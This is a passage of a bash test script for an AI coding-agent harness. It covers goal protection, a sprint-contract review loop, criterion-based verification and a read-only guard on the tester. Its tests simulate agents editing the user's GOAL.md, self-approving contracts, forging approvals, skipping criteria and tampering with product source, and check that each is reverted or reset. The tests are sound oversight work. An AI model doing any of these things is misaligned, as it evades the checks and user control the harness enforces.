$FL claim F001 >/dev/null; $FL pass F001 >/dev/null; $FL fail F001 "broke later" >/dev/null
check "scan finds a pass-then-fail candidate"   '[[ "$($CAL scan | tail -n1)" == *"1 new candidate"* ]]'
cid="$(jq -r '.[0].id' .harness/calibration/candidates.json)"
check "label false_positive records an outcome" '$CAL label "$cid" false_positive >/dev/null && [[ "$($CAL report --json | jq .false_positives)" == 2 ]]'
check "coverage counts features without examples" '[[ "$($CAL report --json | jq .coverage.features_without_examples)" == 2 ]]'
# a comparator that passes a known-bad case is caught, and a new run refuses to start
new_project 1
jq '.cases += [{"id":"K900","name":"engine blind spot","category":"other","expect":{"status":200},"actual":{"status":200},"truth":"fail"}]' .harness/calibration/cases.json > .harness/x && mv .harness/x .harness/calibration/cases.json
check "run exits 2 on a false positive"        '$CAL run --quiet >/dev/null 2>&1; [[ $? -eq 2 ]]'
check "begin --new-run stops with code 13"      'out_has "^CODE=13$" $S begin --new-run'
set_trusted_cfg '.calibration.enabled = false'
check "calibration can be disabled"            'out_has "^DECISION=continue$" $S begin --new-run'

echo "GOAL.md: a living document only the user changes"
goal_project() { new_project 1; printf '## Goal\nship it\n' > .harness/GOAL.md; git add -A; git commit -qm goal; S=.harness/step.sh; B=.harness/backlog.sh; }
goal_project
$S begin --new-run >/dev/null 2>&1; printf '## Goal\nwhatever the agent built\n' > .harness/GOAL.md; git add -A; git commit -qm "agent edit"
$S end > $LOGD/goal1.log 2>&1
check "an agent edit of GOAL.md is restored"        'grep -q "ship it" .harness/GOAL.md'
check "the restore is reported"                     'grep -q "^WARN=.*GOAL.md" $LOGD/goal1.log'
check "the restore is committed"                    'git diff --quiet HEAD -- .harness/GOAL.md && git show HEAD:.harness/GOAL.md | grep -q "ship it"'
check "the rejected text is kept for the user"      'grep -q "whatever the agent built" .harness/tmp/GOAL.rejected.md'
new_project 1; S=.harness/step.sh
$S begin --new-run >/dev/null 2>&1; echo "invented" > .harness/GOAL.md; git add -A; git commit -qm "agent creates goal"
$S end >/dev/null 2>&1
check "a GOAL.md created by an agent is removed"    '[[ ! -e .harness/GOAL.md ]] && [[ -z "$(git ls-files .harness/GOAL.md)" ]]'
goal_project
$S begin --new-run >/dev/null 2>&1; $S end > $LOGD/goal2.log 2>&1
check "an untouched GOAL.md is not reported"        '! grep -q "GOAL.md" $LOGD/goal2.log'
printf '## Goal\nnew direction\n' > .harness/GOAL.md
check "backlog goal commits the user change"        '$B goal "new direction" >/dev/null 2>&1 && git diff --quiet HEAD -- .harness/GOAL.md'
$S begin >/dev/null 2>&1
check "the committed change survives the next session" 'grep -q "new direction" .harness/GOAL.md'
echo "mid-session" >> .harness/GOAL.md
check "backlog goal is refused during a session"    '! $B goal "x" >/dev/null 2>&1'
$S end >/dev/null 2>&1
rm -f .harness/GOAL.md; git add -A; git commit -qm rm >/dev/null 2>&1
check "backlog goal needs a GOAL.md"                '! $B goal "x" >/dev/null 2>&1'
check "/init interviews inside the turn and reviews before finalize" 'grep -q "AskUserQuestion" "$ROOT/commands/init.md" && grep -q -- "--no-interview" "$ROOT/commands/init.md" && ! grep "^allowed-tools:" "$ROOT/commands/init.md" | grep -q AskUserQuestion'
check "agents read GOAL.md"                         '[[ "$(cd "$ROOT/agents" && grep -l "GOAL.md" coder.md tester.md planner.md initializer.md | wc -l | tr -d " ")" == 4 ]]'

echo "sprint contract (core)"
new_project 3
C=.harness/contract.sh; FL=.harness/feature-list.sh
jq '.features[0] |= (.steps=["add","list"] | .verify=["true"] | .examples=[{id:"EX001",name:"a",input:{},expect:{status:200}}])
    | .features[1].steps=["a","b","c"] | .features[2].contract=true' .harness/feature_list.json > .harness/x && mv .harness/x .harness/feature_list.json; $FL lock >/dev/null
cmode() { jq --arg m "$1" '.contract.mode=$m' .harness/config.json > .harness/c && mv .harness/c .harness/config.json; }
check "template ships contracts off"                'jq -e ".contract == {mode:\"off\",max_rounds:2,min_steps:3,require_review:true}" "$ROOT/templates/config.json" >/dev/null'
check "off: no feature needs a contract"            '! $C required F002 && ! $C required F003'
cmode auto
check "auto: by step count or the feature flag"     '! $C required F001 && $C required F002 && $C required F003'
cmode all
check "all: every feature needs one"                '$C required F001'
cmode sometimes
check "an unknown mode is an error, not off"        '$C required F001 >/dev/null 2>&1; [[ $? -eq 2 ]]'
check "claim fails closed on an unknown mode"       '! $FL claim F002 >/dev/null 2>&1'
cmode all
GOOD='{"feature":"F001","scope":{"in":["add and list"],"out":[]},"verification":"replay","assumptions":[],"open_questions":[],"criteria":[
 {"id":"C001","text":"existing case","kind":"example","ref":"EX001","covers":[1]},
 {"id":"C002","text":"empty list","kind":"proposed_example","covers":[2],"example":{"input":{"q":""},"expect":{"status":204}}},
 {"id":"C003","text":"verify command","kind":"verify","command_ref":"verify[0]"},
 {"id":"C004","text":"restart","kind":"probe","observe":"after a restart the list still shows the item"}]}'
cj() { jq "$1" <<<"$GOOD" > $LOGD/ct.json; }
lintbad() { cj "$2"; check "lint rejects $1" "! \$C lint F001 --file $LOGD/ct.json >/dev/null 2>&1"; }
cj .
check "lint accepts a complete contract"            '$C lint F001 --file $LOGD/ct.json >/dev/null'
lintbad "an uncovered step"                 'del(.criteria[1].covers)'
lintbad "a step number out of range"        '.criteria[0].covers=[1,9]'
lintbad "a dropped locked example"          '.criteria[0]={id:"C001",text:"t",kind:"probe",observe:"o",covers:[1]}'
lintbad "an unknown example ref"            '.criteria[0].ref="EX999"'
lintbad "an expect that is empty"           '.criteria[1].example.expect={}'
lintbad "a bad assertion mode"              '.criteria[1].example.assertions={status:"roughly"}'
lintbad "a missing verify command"          '.criteria[2].command_ref="verify[3]"'
lintbad "a probe with nothing to observe"   'del(.criteria[3].observe)'
lintbad "vague success wording"             '.criteria[3].observe="it works correctly"'
lintbad "duplicate criterion ids"           '.criteria[1].id="C001"'
lintbad "an unknown kind"                   '.criteria[3].kind="vibes"'
lintbad "an empty scope"                    '.scope.in=[]'
lintbad "the wrong feature id"              '.feature="F002"'
lintbad "state fields in the content"       '.state="approved"'
shapes() { grep -oE '`\{"(input|steps)"[^`]*`' "$ROOT/agents/coder.md" | tr -d '`'; }
check "the coder prompt shows both example shapes, and they lint as written" '[[ $(shapes | wc -l) -eq 2 ]] && shapes | while IFS= read -r ex; do cj ".criteria[1].example = $ex"; $C lint F001 --file $LOGD/ct.json >/dev/null || exit 1; done'
cj '.criteria[1].example.assertions="then add another"'
check "a rejected proposed example shows the expected shape" 'out_has "\"assertions\": {" $C lint F001 --file $LOGD/ct.json'
check "claim refused without a contract"            'out_has "contract" $FL claim F001; [[ "$($FL claimed)" == "" ]]'
cj 'del(.criteria[1].covers)'
check "propose refuses a contract that fails lint"  '! $C propose F001 --file $LOGD/ct.json >/dev/null 2>&1 && [[ ! -e .harness/contracts/F001.json ]]'
cj .
check "propose stores round 1"                      '$C propose F001 --file $LOGD/ct.json >/dev/null && out_has "F001	proposed	1" $C status F001'
check "claim refused while only proposed"           '! $FL claim F001 >/dev/null 2>&1'
check "needs_revision requires findings"            '! $C review F001 needs_revision >/dev/null 2>&1'
echo '[{"criterion":"C002","issue":"no unicode case"}]' > $LOGD/find.json
check "needs_revision is recorded"                  '$C review F001 needs_revision --file $LOGD/find.json >/dev/null && out_has "needs_revision	1" $C status F001 && jq -e ".verdict == \"needs_revision\" and (.findings|length) == 1" .harness/contracts/F001.review-1.json >/dev/null'
check "a revision is the next round"                '$C propose F001 --file $LOGD/ct.json >/dev/null && out_has "proposed	2" $C status F001'
check "approve locks the contract"                  '$C review F001 approved >/dev/null && out_has "approved	2" $C status F001 && $C check F001'
check "show prints content and state"               'out_has "\"approved\"" $C show F001 && out_has "C004" $C show F001'
check "an approved contract cannot be re-proposed"  '! $C propose F001 --file $LOGD/ct.json >/dev/null 2>&1'
check "review needs a proposed contract"            '! $C review F001 approved >/dev/null 2>&1'
cp .harness/contracts/F001.json $LOGD/keep.json
jq 'del(.criteria[3])' $LOGD/keep.json > .harness/contracts/F001.json
check "a changed contract is detected"              'out_has "changed after approval" $C check F001; ! $FL claim F001 >/dev/null 2>&1'
cp $LOGD/keep.json .harness/contracts/F001.json
$FL red F001 --skip t >/dev/null
check "claim allowed with an approved contract"     '$FL claim F001 >/dev/null'
$FL fail F001 x >/dev/null
check "a failed attempt keeps the contract"         '$C check F001'
jq '.features[0].steps += ["restart"]' .harness/feature_list.json > .harness/x && mv .harness/x .harness/feature_list.json; $FL lock >/dev/null
check "a spec change makes the contract stale"      'out_has "stale" $C check F001; ! $C check F001 >/dev/null 2>&1'
cj '.criteria[3].covers=[3]'
check "a stale contract can be proposed again"      '$C propose F001 --file $LOGD/ct.json >/dev/null && out_has "proposed	1" $C status F001'
check "unknown feature is refused"                  '! $C propose F999 --file $LOGD/ct.json >/dev/null 2>&1'
new_project 2; cmode all   # finding severity, on a fresh feature
jq '.features[0] |= (.steps=["add","list"] | .verify=["true"] | .examples=[{id:"EX001",name:"a",input:{},expect:{status:200}}])' .harness/feature_list.json > .harness/x && mv .harness/x .harness/feature_list.json; $FL lock >/dev/null
cj .; $C propose F001 --file $LOGD/ct.json >/dev/null
check "the severity cases start from a proposal"    'out_has "proposed	1" $C status F001'
fj() { printf '%s' "$1" > $LOGD/sev.json; }
rv() { $C review F001 "$1" --file $LOGD/sev.json; }
fj '[{"issue":"x","severity":"minor"}]'
check "an unknown severity is refused"              '! rv needs_revision >/dev/null 2>&1'
fj '[{"criterion":"C002","issue":"one more boundary value","severity":"advisory"}]'
check "advisory findings alone cannot send it back" 'out_has "approve" rv needs_revision; ! rv needs_revision >/dev/null 2>&1 && ! rv needs_human >/dev/null 2>&1'
fj '[{"criterion":"C002","issue":"wrong status","severity":"blocking"}]'
check "an approval cannot carry a blocking finding" '! rv approved >/dev/null 2>&1'
fj '[{"criterion":"C002","issue":"no severity given"}]'
check "a finding without severity is blocking"      '! rv approved >/dev/null 2>&1 && out_has "proposed	1" $C status F001'
fj '[{"issue":"rule has no check","severity":"blocking"},{"criterion":"C002","issue":"same advice","severity":"advisory"}]'
rv needs_revision >/dev/null; $C propose F001 --file $LOGD/ct.json >/dev/null
fj '[{"issue":"criteria contradict","severity":"blocking"},{"criterion":"C002","issue":"same advice","severity":"advisory"}]'
rv needs_revision >/dev/null
check "repeated advice is not a repeated finding"   '[[ "$($C info F001 | jq .repeated)" == false ]]'
check "the question carries blocking findings only" '$C escalate F001 >/dev/null && out_has "criteria contradict" $FL questions && ! out_has "same advice" $FL questions'
$FL answer F001 ok >/dev/null; $C propose F001 --file $LOGD/ct.json >/dev/null
fj '[{"criterion":"C002","issue":"try a unicode value too","severity":"advisory"}]'
check "approve may carry advisory notes"            'rv approved >/dev/null && $C check F001 && out_has "\[C002\] try a unicode value too" $C notes F001'
cmode off
check "off: claim ignores contracts"                '$FL claim F002 >/dev/null'

echo "sprint contract (loop)"
contract_project() { # [jq filter on config]
  new_project 2; set_trusted_cfg ".contract.mode = \"all\" ${1:-}"; git add -A; git commit -qm contract >/dev/null 2>&1 || true
  export FAKE_CONTRACT_LOG="$LOGD/contract.calls"; : > "$FAKE_CONTRACT_LOG"; C=.harness/contract.sh; S=.harness/step.sh; FL=.harness/feature-list.sh; }
once() { .harness/run.sh --once >$LOGD/loop.log 2>&1; }
calls() { cut -d' ' -f1 "$FAKE_CONTRACT_LOG" | tr '\n' ' ' | sed 's/ *$//'; }
fstat() { jq -r --arg id "$1" '.features[] | select(.id == $id) | .status' .harness/feature_list.json; }
contract_project
once
check "contract, review, implement in one session"   '[[ "$(calls)" == "propose review implement" ]]'
check "the approved feature passes"                  '[[ "$(fstat F001)" == passing ]] && $C check F001 >/dev/null'
check "the session leaves a clean tree"              '[[ -z "$(git status --porcelain)" ]]'
contract_project
FAKE_REVIEW=once once
check "a revision loops inside the session"          '[[ "$(calls)" == "propose review propose review implement" && "$(fstat F001)" == passing ]]'
contract_project
FAKE_REVIEW=needs_revision once
check "too many rounds go to a human"                '[[ "$(calls)" == "propose review propose review" && "$(fstat F001)" == needs_human ]]'
check "the question names the contract stage"        'out_has "stage: contract.*problem in round 2" $FL questions'
check "nothing was implemented without a contract"   '[[ ! -e src_F001.txt ]]'
$FL answer F001 "one error case is enough" >/dev/null; : > "$FAKE_CONTRACT_LOG"
FAKE_TASK_LOG=$LOGD/ct.tasks once
check "after the answer a new cycle starts"          '[[ "$(calls)" == "propose review implement" && "$(fstat F001)" == passing ]] && grep -q "CONTRACT PROPOSAL.*one error case is enough" $LOGD/ct.tasks && jq -e ".round == 1" .harness/contracts/F001.state.json >/dev/null'
contract_project '| .contract.max_rounds = 4'
FAKE_REVIEW=same once
check "a repeated finding escalates early"           '[[ "$(calls)" == "propose review propose review" && "$(fstat F001)" == needs_human ]]'
contract_project
FAKE_REVIEW=needs_human once
check "needs_human asks at once"                     '[[ "$(calls)" == "propose review" && "$(fstat F001)" == needs_human ]]'
contract_project
FAKE_PROPOSER=selfapprove once
check "a proposer cannot approve its own contract"   '[[ "$(calls)" == "propose review implement" ]]'
contract_project
FAKE_PROPOSER=editcode once
check "code written while proposing is reverted"     '[[ ! -e early-impl.txt ]] && [[ "$(calls)" == "propose" && ! -e src_F001.txt ]]'
contract_project
FAKE_REVIEW=rewrite once
check "a reviewer that rewrites the contract voids its approval" '[[ "$(calls)" == "propose review" && ! -e src_F001.txt ]] && ! $C check F001 >/dev/null 2>&1'
contract_project
FAKE_PROPOSER=idle once
check "no progress ends the contract loop"           '[[ "$(calls)" == "propose" && ! -e src_F001.txt ]] && grep -q "session 1 done" $LOGD/loop.log'
contract_project
$S begin --new-run >/dev/null 2>&1
jq -n '{feature:"F001",scope:{in:["x"]},verification:"v",criteria:[{id:"C001",text:"t",kind:"probe",observe:"o",covers:[1]}]}' > $LOGD/forge.json
$C propose F001 --file $LOGD/forge.json >/dev/null; $C review F001 approved >/dev/null; $FL claim F001 >/dev/null
$S end > $LOGD/forge.log 2>&1
check "a claim on an approval the gate never saw is reset" '[[ "$(fstat F001)" == failing ]] && grep -q "^UNVERIFIED_RESET=.*F001" $LOGD/forge.log'
contract_project
set_trusted_cfg '.contract.require_review = false'
once
check "require_review=false skips the reviewer"      '[[ "$(calls)" == "propose implement" && "$(fstat F001)" == passing ]]'
contract_project
FAKE_MODE=idle once; : > "$FAKE_CONTRACT_LOG"; once
check "a retry keeps the approved contract"          '[[ "$(calls)" == "implement" && "$(fstat F001)" == passing ]]'
contract_project '| .contract.reviewer_model = "haiku" | .contract.proposer_model = "opus"'
check "the contract steps have their own agents and models" 'out_has "^TYPE=wreck-it-ralph:coder$" $S spawn-info contract && out_has "^MODEL=opus$" $S spawn-info contract && out_has "^TYPE=wreck-it-ralph:tester$" $S spawn-info contract-review && out_has "^MODEL=haiku$" $S spawn-info contract-review'
set_trusted_cfg '.parallel.max_workers = 3'; $S begin --new-run >/dev/null 2>&1
check "contracts run one coder at a time"            'out_has "^WORKERS=1$" $S fanout plan'
check "the coder step is skipped until approval"     'out_has "^SKIP:.*contract" $S task coder'
$S end >/dev/null 2>&1
new_project 1
$S begin --new-run >/dev/null 2>&1
check "off: no contract action"                      'out_has "^ACTION=none$" $S contract next'
$S end >/dev/null 2>&1
contract_project
FAKE_REVIEW=once FAKE_ADVICE="also try unicode" FAKE_TASK_LOG=$LOGD/sev.tasks once
check "the proposer is told what must change and what is optional" 'grep -q "CONTRACT PROPOSAL.*fix each.*problem in round 1.*Optional.*also try unicode" $LOGD/sev.tasks'
check "the reviewer is told how to grade findings"   'grep -q "CONTRACT REVIEW.*blocking.*advisory" $LOGD/sev.tasks'
check "a later round knows the earlier blocking findings and that it is the last" 'grep -q "CONTRACT REVIEW of F001 (round 2).*Round 1 blocked on.*problem in round 1.*last round" $LOGD/sev.tasks && ! grep -q "CONTRACT REVIEW of F001 (round 1).*last round" $LOGD/sev.tasks'
check "advisory notes reach coder and tester"        '[[ $(grep -c "Reviewer notes.*advisory.*also try unicode" $LOGD/sev.tasks) -eq 2 ]]'
check "the tester prompt grades review findings"     'grep -q "severity" "$ROOT/agents/tester.md" && grep -q "advisory" "$ROOT/agents/tester.md"'
check "/run drives the contract loop"                'grep -q "step.sh contract next" "$ROOT/commands/run.md"'
check "agents know both contract modes"              'grep -q "CONTRACT PROPOSAL" "$ROOT/agents/coder.md" && grep -q "CONTRACT REVIEW" "$ROOT/agents/tester.md"'
unset FAKE_CONTRACT_LOG

echo "sprint contract (verify)"
new_project 2
C=.harness/contract.sh; FL=.harness/feature-list.sh; R=.harness/report.sh; RJ=.harness/evidence/F001/report.json
set_trusted_cfg '.contract.mode = "all" | .replay = {adapter:"cli", command:"echo"}'
jq '.features[0] |= (.steps=["say hi"] | .examples=[{id:"EX001",name:"hi",input:{args:["hi"]},expect:{stdout:"hi"}}])' .harness/feature_list.json > .harness/x && mv .harness/x .harness/feature_list.json; $FL lock >/dev/null
jq -n '{feature:"F001",scope:{in:["hi"]},verification:"replay",criteria:[{id:"C001",text:"the locked case",kind:"example",ref:"EX001",covers:[1]},
  {id:"C002",text:"unicode",kind:"probe",observe:"the same text is printed back"}]}' > $LOGD/v.json
$C propose F001 --file $LOGD/v.json >/dev/null; $C review F001 approved >/dev/null; $FL red F001 --skip t >/dev/null; $FL claim F001 >/dev/null
.harness/replay.sh F001 >/dev/null 2>&1
crit() { echo "$1" > $LOGD/crit.json; }
rep() { $R F001 "$1" "$2" --criteria $LOGD/crit.json; }
check "pass is refused while a criterion is not reported" '! $R F001 pass "" >$LOGD/v1.log 2>&1 && grep -q "C002=not_run" $LOGD/v1.log && [[ "$($FL claimed)" == F001 ]]'
crit '[{"id":"C002","status":"pass","observed":"  "}]'
check "a result needs an observation"                     '! rep pass "" >$LOGD/v2.log 2>&1 && grep -q "observed" $LOGD/v2.log'
crit '[{"id":"C002","status":"pass","observed":"ok"},{"id":"C009","status":"pass","observed":"ok"}]'
check "the tester cannot add criteria"                    '! rep pass "" >$LOGD/v3.log 2>&1 && grep -q "C009" $LOGD/v3.log'
crit '[{"id":"C002","status":"maybe","observed":"ok"}]'
check "an unknown criterion status is refused"            '! rep pass "" >/dev/null 2>&1'
crit '[{"id":"C002","status":"fail","observed":"printed question marks"}]'
check "one failed criterion refuses a pass"               '! rep pass "" >$LOGD/v4.log 2>&1 && grep -q "C002=fail" $LOGD/v4.log'
crit '[{"id":"C001","status":"fail","observed":"wrong under load"},{"id":"C002","status":"pass","observed":"ok"}]'
check "the tester can fail an example criterion"          '! rep pass "" >$LOGD/v5.log 2>&1 && grep -q "C001=fail" $LOGD/v5.log'
crit '[{"id":"C002","status":"fail","observed":"printed question marks"}]'
check "a fail verdict records the criteria"               'rep fail "unicode broken" >/dev/null && jq -e ".contract | .total == 2 and .passed == 1 and .failed == 1 and .not_run == 0" $RJ >/dev/null'
check "the failure note names the criterion"              'jq -r ".features[0].notes" .harness/feature_list.json | grep -q "failed contract criteria: C002"'
$FL red F001 --skip t >/dev/null; $FL claim F001 >/dev/null; .harness/replay.sh F001 >/dev/null 2>&1
crit '[{"id":"C001","status":"pass","observed":"ignored, replay decides"},{"id":"C002","status":"pass","observed":"printed héllo"}]'
rm .harness/evidence/F001/EX001/result.json
check "an example criterion comes from the replay only"   '! rep pass "" >/dev/null 2>&1'
.harness/replay.sh F001 >/dev/null 2>&1
cp .harness/contracts/F001.json $LOGD/vkeep.json; jq 'del(.criteria[1])' $LOGD/vkeep.json > .harness/contracts/F001.json
check "a contract changed after approval cannot pass"     'echo "[]" > $LOGD/crit.json; ! rep pass "" >$LOGD/v6.log 2>&1 && grep -q "approved" $LOGD/v6.log'
cp $LOGD/vkeep.json .harness/contracts/F001.json
crit '[{"id":"C002","status":"pass","observed":"printed héllo"}]'
check "all criteria passing passes the feature"           'rep pass "" >/dev/null && [[ "$($FL ids --status passing)" == F001 ]]'
check "the report pins the contract hash"                 '[[ "$(jq -r .contract.sha256 $RJ)" == "$($C info F001 | jq -r .hash)" ]] && grep -q "C002" .harness/evidence/F001/report.md'
check "report check accepts the complete verdict"         '$R check F001'
jq '.contract.sha256 = "x"' $RJ > $LOGD/rj && cp $LOGD/rj $RJ
check "report check rejects another contract hash"        '! $R check F001 >/dev/null 2>&1'
jq 'del(.contract)' $RJ > $LOGD/rj && cp $LOGD/rj $RJ
check "report check rejects a verdict without criteria"   '! $R check F001 >/dev/null 2>&1'
set_trusted_cfg '.contract.mode = "off"'
check "off: the report ignores contracts"                 '$FL fail F001 x >/dev/null; $FL red F001 --skip t >/dev/null; $FL claim F001 >/dev/null; .harness/replay.sh F001 >/dev/null 2>&1; $R F001 pass "" >/dev/null && jq -e ".contract == null" $RJ >/dev/null && $R check F001'

contract_project
FAKE_TESTER=bypass once
check "a pass that skipped the criteria is reset"         '[[ "$(fstat F001)" == failing ]] && jq -r ".features[0].notes" .harness/feature_list.json | grep -q "evidence"'
contract_project
FAKE_TESTER=failcrit once
check "a failed criterion fails the feature in the loop"  '[[ "$(fstat F001)" == failing ]] && jq -e ".contract.failed == 1" .harness/evidence/F001/report.json >/dev/null'
FAKE_TASK_LOG=$LOGD/vf.tasks once
check "the retry task names the failed criterion"         'grep -q "Failed contract criteria.*C001" $LOGD/vf.tasks'
contract_project
FAKE_TASK_LOG=$LOGD/vt.tasks once
check "the tester task asks for criterion results"        'grep -q -- "--criteria" $LOGD/vt.tasks'
check "agents describe criterion verification"            'grep -q -- "--criteria" "$ROOT/agents/tester.md" && grep -q "contract.sh show" "$ROOT/agents/coder.md"'
check "contracts may not rewire the verification setup"    '[[ "$(grep -l "verification setup" "$ROOT/agents/coder.md" "$ROOT/agents/tester.md" | wc -l | tr -d " ")" == 2 ]]'
unset FAKE_CONTRACT_LOG

# tester read-only guard (fake tester edits the product)
guard_project() { new_project 1; git add -A; git commit -qm base >/dev/null 2>&1 || true; }
guard_project
FAKE_MODE=testeredit .harness/run.sh --once >$LOGD/g1.log 2>&1
check "tester edit of tracked source is reverted"  '[[ "$(cat src_F001.txt)" == "impl F001" ]]'
check "tester that edited source cannot pass"      '[[ "$(st_of F001)" != PASS ]] && jq -r ".features[0].notes" .harness/feature_list.json | grep -q "modified product source"'
check "the revert is committed (clean tree)"        '[[ -z "$(git status --porcelain)" ]]'
guard_project
FAKE_MODE=testerstray .harness/run.sh --once >$LOGD/g2.log 2>&1
check "tester probe leftovers are removed"          '[[ ! -e probe-leftover.txt ]]'
check "leftovers alone do not void the verdict"     '[[ "$(st_of F001)" == PASS ]]'
guard_project
FAKE_MODE=testerharness .harness/run.sh --once >$LOGD/g3.log 2>&1
check "tester may write under .harness/"            '[[ "$(st_of F001)" == PASS ]] && out_has "harness: tester progress entry" git log --oneline'
guard_project
set_trusted_cfg '.tester.read_only = false'
FAKE_MODE=testeredit .harness/run.sh --once >$LOGD/g4.log 2>&1
check "tester.read_only=false disables the guard"   '[[ "$(cat src_F001.txt)" == *hacked* ]]'

# structured findings reach the coder's next task
new_project 1
$FL claim F001 >/dev/null
printf '[{"kind":"probe","criterion":"EX001","input":"empty name","expected":"400","observed":"500","severity":"major"}]' > $LOGD/findings.json
check "report fail stores structured findings"      '.harness/report.sh F001 fail "500 on empty name" --findings $LOGD/findings.json >/dev/null && [[ "$(jq ".findings | length" .harness/evidence/F001/report.json)" == 1 ]]'
$S begin --new-run >/dev/null 2>&1
check "the coder task carries the tester findings"  'out_has "expected \"400\" observed \"500\"" $S task coder'
check "report rejects a malformed findings file"    'echo "{}" > $LOGD/bad.json; ! .harness/report.sh F001 fail "x" --findings $LOGD/bad.json >/dev/null 2>&1'

echo; echo "passed: $PASS  failed: $FAIL"
[[ $FAIL -eq 0 ]]
